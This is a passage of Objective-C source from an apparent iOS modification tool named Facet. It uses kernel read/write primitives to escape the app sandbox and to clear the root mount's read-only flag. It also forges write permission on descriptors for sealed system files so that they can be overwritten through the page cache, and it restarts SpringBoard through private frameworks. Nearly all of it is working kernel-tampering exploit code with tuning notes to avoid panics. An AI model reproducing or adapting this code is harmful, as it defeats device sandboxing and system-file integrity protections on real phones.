            FacetSetError(@"sandbox has not been escaped");
            return -1;
        }
        uint64_t fileglob = 0, header = 0;
        if (!FacetResolveFileglob(fd, &fileglob, &header)) return -2;
        if (((uint32_t)header & 3) == 3) {
            FacetLog(@"descriptor %d already writable", fd);
            return 0;
        }
        // Balance the later close(): vn_close drops v_writecount when FWRITE is
        // set and panics on underflow, so bump it once (exact write on the
        // long-lived vnode rather than on the fileglob).
        uint64_t vnode = 0;
        if (!FacetResolveVnode(fileglob, &vnode)) return -8;
        if (!FacetRead64Raw(vnode + kVnodeVWritecount, &header) ||
            (uint32_t)header > 64) {
            FacetSetError(@"v_writecount word 0x%llx implausible", (unsigned long long)header);
            return -8;
        }
        if ((uint32_t)header == 0) {
            // max carrier only: sets bit 0 without a zero store (see above).
            uint64_t bumped = header | 1ULL;
            FacetLog(@"fg: v_writecount 0x%llx -> 0x%llx (max carrier)", (unsigned long long)header,
                     (unsigned long long)bumped);
            int status = FacetKMax64(vnode + kVnodeVWritecount, bumped);
            FacetLog(@"fg: writecount max write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"v_writecount bump failed (%d): %@", status, krw_last_error());
                return -8;
            }
            usleep(kKRWWriteSettleMicros);
        }
        FacetLog(@"fg: setting FWRITE with max carrier");
        int status = FacetKMax64(fileglob + 0x10, 0x0000000100000003ULL);
        FacetLog(@"fg: max carrier returned %d", status);
        if (status != KRWStatusOK) {
            FacetSetError(@"fileglob FWRITE set failed (%d): %@", status, krw_last_error());
            return -6;
        }
        usleep(kKRWWriteSettleMicros);
        uint64_t after = 0;
        if (!FacetRead64Raw(fileglob + 0x10, &after) ||
            (uint32_t)after != 3 || (uint32_t)(after >> 32) != 1) {
            FacetSetError(@"fileglob flag readback 0x%llx", (unsigned long long)after);
            return -7;
        }
        FacetLog(@"descriptor %d is writable", fd);
        return 0;
    }
}

static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut) {
    uint64_t raw = 0;
    FacetLog(@"sys: reading fg_data (vnode) at fileglob+0x%x", kFileglobFgData);
    if (!FacetRead64Raw(fileglob + kFileglobFgData, &raw)) return NO;
    uint64_t vnode = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(vnode)) {
        FacetSetError(@"fg_data 0x%llx is not a heap pointer", (unsigned long long)raw);
        return NO;
    }
    *vnodeOut = vnode;
    return YES;
}

// Session-wide caches: each zero-carrier write is a risk, so the mount is
// made writable and the flags offset resolved only once per boot.
static uint32_t gMountFlagOffset = 0;
static uint64_t gMountMadeWritable = 0;

static BOOL FacetResolveMount(uint64_t vnode, uint64_t *mountOut, uint32_t *flagOffsetOut) {
    uint64_t raw = 0;
    FacetLog(@"sys: reading v_mount at vnode+0x%x", kVnodeVMount);
    if (!FacetRead64Raw(vnode + kVnodeVMount, &raw)) return NO;
    uint64_t mount = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(mount)) {
        FacetSetError(@"v_mount 0x%llx is not a heap pointer", (unsigned long long)raw);
        return NO;
    }
    if (gMountFlagOffset && gMountMadeWritable == mount) {
        *mountOut = mount;
        *flagOffsetOut = gMountFlagOffset;
        return YES;
    }
    static const uint32_t candidates[] = {0x70, 0x68, 0x78, 0x60, 0x80};
    for (unsigned i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        uint64_t word = 0;
        if (!FacetRead64Raw(mount + candidates[i], &word)) return NO;
        uint32_t flags = (uint32_t)word;
        // MNT_ROOTFS (0x4000) identifies the flags word.
        if (flags & 0x4000) {
            FacetLog(@"sys: mount=0x%llx mnt_flag@+0x%x = 0x%08x kern=0x%08x",
                     (unsigned long long)mount, candidates[i], flags,
                     (uint32_t)(word >> 32));
            *mountOut = mount;
            *flagOffsetOut = candidates[i];
            return YES;
        }
    }
    FacetSetError(@"no MNT_ROOTFS flags word in mount 0x%llx", (unsigned long long)mount);
    return NO;
}

// Read-only file-layout proof. No mount flag or writecount is changed here.
// This is the gate that prevents a supported ANE profile from writing through
// an unverified proc/fileglob/vnode layout on a new device.
static BOOL FacetValidateFileLayout(void) {
    const char *path = "/System/Library/Fonts/Core/SFUI.ttf";
    int descriptors[6] = {-1, -1, -1, -1, -1, -1};
    for (unsigned index = 0; index < 6; index++) {
        descriptors[index] = open(path, O_RDONLY);
        if (descriptors[index] < 0) {
            FacetSetError(@"file layout probe could not open SFUI: errno=%d", errno);
            break;
        }
    }
    uint64_t fileglob = 0, header = 0, vnode = 0, mount = 0, writecount = 0;
    uint32_t flagOffset = 0;
    BOOL ok = descriptors[5] >= 0 &&
        FacetResolveFileglob(descriptors[0], &fileglob, &header) &&
        FacetResolveVnode(fileglob, &vnode) &&
        FacetResolveMount(vnode, &mount, &flagOffset) &&
        FacetRead64Raw(vnode + kVnodeVWritecount, &writecount) &&
        (uint32_t)writecount <= 64;
    for (unsigned index = 0; index < 6; index++) {
        if (descriptors[index] >= 0) close(descriptors[index]);
    }
    // Closed fileprocs/fileglobs must not remain the carrier's last target.
    FacetKRWFileParkCarrier();
    if (ok) {
        FacetLog(@"file layout validated: fileglob=0x%llx vnode=0x%llx mount=0x%llx mnt_flag=0x%x",
                 fileglob, vnode, mount, flagOffset);
    } else if (!FacetKRWFileLastError().length) {
        FacetSetError(@"fileglob/vnode/mount layout validation failed");
    }
    return ok;
}

// Steps, each logged durably: clear MNT_RDONLY, bump v_writecount, add FWRITE.
// Afterwards mmap(PROT_WRITE|MAP_SHARED) on `fd` writes through the page cache.
FOUNDATION_EXPORT int FacetKRWFileUnlockSystemDescriptor(int fd) {
    @autoreleasepool {
        if (!gEscaped) {
            FacetSetError(@"sandbox has not been escaped");
            return -1;
        }
        uint64_t fileglob = 0, header = 0, vnode = 0, mount = 0, word = 0;
        uint32_t flagOffset = 0;
        if (!FacetResolveFileglob(fd, &fileglob, &header)) return -2;
        if (!FacetResolveVnode(fileglob, &vnode)) return -3;
        if (!FacetResolveMount(vnode, &mount, &flagOffset)) return -4;

        int status = KRWStatusOK;
        // 1. mount read-write (idempotent: skip when an earlier unlock left it RW)
        if (!FacetRead64Raw(mount + flagOffset, &word)) return -5;
        uint64_t rwWord = word & ~1ULL;
        if (rwWord == word || gMountMadeWritable == mount) {
            FacetLog(@"sys: mount already writable");
        } else {
            FacetLog(@"sys: clearing MNT_RDONLY (exact write 0x%llx -> 0x%llx)",
                     (unsigned long long)word, (unsigned long long)rwWord);
            status = krw_kwrite64_exact(mount + flagOffset, rwWord);
            FacetLog(@"sys: mount exact write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"mnt_flag clear failed (%d): %@", status, krw_last_error());
                return -6;
            }
            usleep(kKRWWriteSettleMicros);
            gMountMadeWritable = mount;
        }
        gMountFlagOffset = flagOffset;

        // 2. v_writecount + 1 so close() with FWRITE stays balanced (only
        //    needed once per vnode; a previous unlock leaves it bumped)
        if (!FacetRead64Raw(vnode + kVnodeVWritecount, &word) ||
            (uint32_t)word > 64) {
            FacetSetError(@"v_writecount word 0x%llx implausible", (unsigned long long)word);
            return -7;
        }
        // The max carrier alone sets bit 0 (0 -> 1); the high half stays.
        // No zero carrier here: after a zero store the gadget also reads
        // target+0x100/+0x108 as an array, and on a vnode those are live
        // pointers, which faults intermittently.
        uint64_t bumped = word | 1ULL;
        if (bumped == word) {
            FacetLog(@"sys: v_writecount already positive (0x%llx)", (unsigned long long)word);
        } else {
            FacetLog(@"sys: v_writecount 0x%llx -> 0x%llx (max carrier)", (unsigned long long)word,
                     (unsigned long long)bumped);
            status = FacetKMax64(vnode + kVnodeVWritecount, bumped);
            FacetLog(@"sys: writecount max write returned %d", status);
            if (status != KRWStatusOK) {
                FacetSetError(@"v_writecount bump failed (%d): %@", status, krw_last_error());
                return -8;
            }
            usleep(kKRWWriteSettleMicros);
        }

        // 3. FWRITE on the descriptor
        status = FacetKMax64(fileglob + 0x10, 0x0000000100000003ULL);
        FacetLog(@"sys: FWRITE max carrier returned %d", status);
        if (status != KRWStatusOK) {
            FacetSetError(@"FWRITE set failed (%d): %@", status, krw_last_error());
            return -9;
        }
        usleep(kKRWWriteSettleMicros);
        uint64_t after = 0;
        if (!FacetRead64Raw(fileglob + 0x10, &after) || (uint32_t)after != 3) {
            FacetSetError(@"fileglob flag readback 0x%llx", (unsigned long long)after);
            return -10;
        }
        FacetLog(@"sys: descriptor %d unlocked: mnt=0x%llx writecount=0x%llx fg=0x%llx",
                 fd, (unsigned long long)rwWord, (unsigned long long)bumped,
                 (unsigned long long)after);
        return 0;
    }
}

// Nothing to undo for sealed files: v_writecount was bumped, so closing the
// descriptor with FWRITE set is balanced, and the root mount stays flagged
// writable in the kernel's view only (the volume is a read-only snapshot).
// Restoring fg_flag needs the zero carrier, whose transient all-zero
// fg_flag/fg_type window lets the kernel free the fileglob mid-write.
FOUNDATION_EXPORT int FacetKRWFileRestoreSystemDescriptor(int fd) {
    FacetLog(@"sys: descriptor %d keeps FWRITE (writecount bumped); no restore write", fd);
    return 0;
}

// Data-volume descriptors keep FWRITE: closing them is balanced because
// v_writecount was bumped at unlock time. No restore write is issued.
FOUNDATION_EXPORT int FacetKRWFileRestoreDescriptor(int fd) {
    FacetLog(@"descriptor %d keeps FWRITE (writecount bumped); no restore write", fd);
    return 0;
}

FOUNDATION_EXPORT int FacetKRWFileEscapeSandbox(void) {
    @autoreleasepool {
        if (gEscaped) return 0;
        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens =
            FacetKRWIssueSandboxTokens(@[@"/", @"/private/var"], &failure);
        if (tokens.count == 0) {
            if (failure.length) FacetSetError(@"%@", failure);
            return -1;
        }
        int consumed = 0;
        for (NSString *path in tokens) {
            if (sandbox_extension_consume(tokens[path].UTF8String) >= 0) {
                consumed++;
            }
        }
        if (consumed == 0) {
            FacetSetError(@"sandbox tokens were issued but none could be consumed");
            return -2;
        }
        int fd = open("/private/var/mobile", O_RDONLY | O_DIRECTORY);
        if (fd < 0) {
            FacetSetError(@"sandbox escape verification failed: errno=%d (%s)",
                          errno, strerror(errno));
            return -3;
        }
        close(fd);
        gEscaped = YES;
        gLastError = @"";
        FacetLog(@"sandbox escaped (%d token(s) consumed)", consumed);
        return 0;
    }
}

FOUNDATION_EXPORT int FacetKRWFileEnd(void) {
    FacetKRWFileParkCarrier();
    @autoreleasepool {
        int status = 0;
        if (gBulkOpen) {
            status = krw_kread_bulk_session_end();
            if (status != KRWStatusOK) {
                FacetSetError(@"bulk-read session end failed (%d): %@",
                              status, krw_last_error());
            }
            gBulkOpen = NO;
        }
        gPrepared = NO;
        gEscaped = NO;
        gOurProc = 0;
        gOurTask = 0;
        gTaskMapAddress = 0;
        return status == KRWStatusOK ? 0 : -1;
    }
}

FOUNDATION_EXPORT BOOL FacetKRWFileIsPrepared(void) { return gPrepared; }
FOUNDATION_EXPORT BOOL FacetKRWFileIsSandboxEscaped(void) { return gEscaped; }
FOUNDATION_EXPORT uint64_t FacetKRWFileOurProc(void) { return gOurProc; }
FOUNDATION_EXPORT uint64_t FacetKRWFileOurTask(void) { return gOurTask; }
FOUNDATION_EXPORT NSString *FacetKRWFileLastError(void) {
    return gLastError ?: @"";
}

// Attempt a normal SpringBoard restart through the same private
// SBSRelaunchAction / FBSSystemService path used by jailbreak-era respring
// helpers. Unlike NeoSpring, this does not induce memory pressure, so dirty
// page-cache overwrites of sealed files are not evicted. Returns 0 when the
// action was handed to FBSSystemService; callers should fall back to NeoSpring
// on any non-zero value.
FOUNDATION_EXPORT int FacetTryPrivateRespring(long long options) {
    dlopen("/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices", RTLD_LAZY);
    dlopen("/System/Library/PrivateFrameworks/FrontBoardServices.framework/FrontBoardServices", RTLD_LAZY);
    Class actionClass = NSClassFromString(@"SBSRelaunchAction");
    Class serviceClass = NSClassFromString(@"FBSSystemService");
    if (!actionClass || !serviceClass) return -1;
    SEL actionSel = NSSelectorFromString(@"actionWithReason:options:targetURL:");
    if (![actionClass respondsToSelector:actionSel]) return -2;
    typedef id (*ActionFn)(id, SEL, id, long long, id);
    id action = ((ActionFn)objc_msgSend)((id)actionClass, actionSel, @"Facet respring", options, nil);
    if (!action) return -3;
    SEL sharedSel = NSSelectorFromString(@"sharedService");
    if (![serviceClass respondsToSelector:sharedSel]) return -4;
    id service = ((id (*)(id, SEL))objc_msgSend)((id)serviceClass, sharedSel);
    if (!service) return -5;
    SEL send3 = NSSelectorFromString(@"sendActions:withResult:withError:");
    SEL send2 = NSSelectorFromString(@"sendActions:withResult:");
    if ([service respondsToSelector:send3]) {
        typedef void (*SendFn)(id, SEL, NSSet *, id, id);
        ((SendFn)objc_msgSend)(service, send3, [NSSet setWithObject:action], nil, nil);
    } else if ([service respondsToSelector:send2]) {
        typedef void (*SendFn)(id, SEL, NSSet *, id);
        ((SendFn)objc_msgSend)(service, send2, [NSSet setWithObject:action], nil);
    } else {
        return -6;
    }
    return 0;
}
